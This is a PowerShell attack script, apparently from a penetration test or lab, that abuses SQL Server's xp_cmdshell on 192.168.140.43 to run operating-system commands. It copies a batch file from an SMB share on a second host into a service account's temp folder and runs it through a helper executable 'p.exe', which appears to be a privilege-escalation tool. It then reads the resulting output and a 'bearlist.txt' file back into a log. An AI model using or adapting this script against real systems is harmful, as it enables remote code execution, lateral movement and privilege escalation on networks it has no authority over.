$ErrorActionPreference = 'Continue'
$out = 'C:\Windows\Temp\sql105.out.txt'
function W($s) { Add-Content -Path $out -Value $s }
Set-Content -Path $out -Value ("START " + (Get-Date).ToString('s') + " whoami=" + (whoami))
Add-Type -AssemblyName System.Data
$master = 'Server=192.168.140.43,1433;Database=master;Integrated Security=SSPI;TrustServerCertificate=True;Connect Timeout=10;Application Name=sql105'
function X($label, $cmdline) {
  W ("=== XP " + $label + " ===")
  try {
    $c = New-Object System.Data.SqlClient.SqlConnection $master
    $c.Open()
    $cm = $c.CreateCommand()
    $cm.CommandText = "EXEC xp_cmdshell '" + $cmdline.Replace("'", "''") + "'"
    $cm.CommandTimeout = 120
    $rd = $cm.ExecuteReader()
    while ($rd.Read()) {
      if (-not $rd.IsDBNull(0)) { W ([string]$rd.GetValue(0)) }
    }
    $rd.Close()
    $c.Close()
  } catch { W ("XPERR " + $_.Exception.Message) }
}
X 'copy_sys1' 'cmd /c copy /y \\192.168.140.40\pub\sys1.bat C:\Users\svc_sqlsummit\AppData\Local\Temp\sys1.bat 2>&1'
X 'run_sys1' 'cmd /c C:\Users\svc_sqlsummit\AppData\Local\Temp\p.exe "cmd.exe /c C:\Users\svc_sqlsummit\AppData\Local\Temp\sys1.bat" 2>&1'
X 'type_out' 'cmd /c type C:\ProgramData\Summit\sys1.out.txt 2>&1'
X 'type_bearlist' 'cmd /c type C:\ProgramData\Summit\bearlist.txt 2>&1'
W 'SQL105_WORKER_DONE'
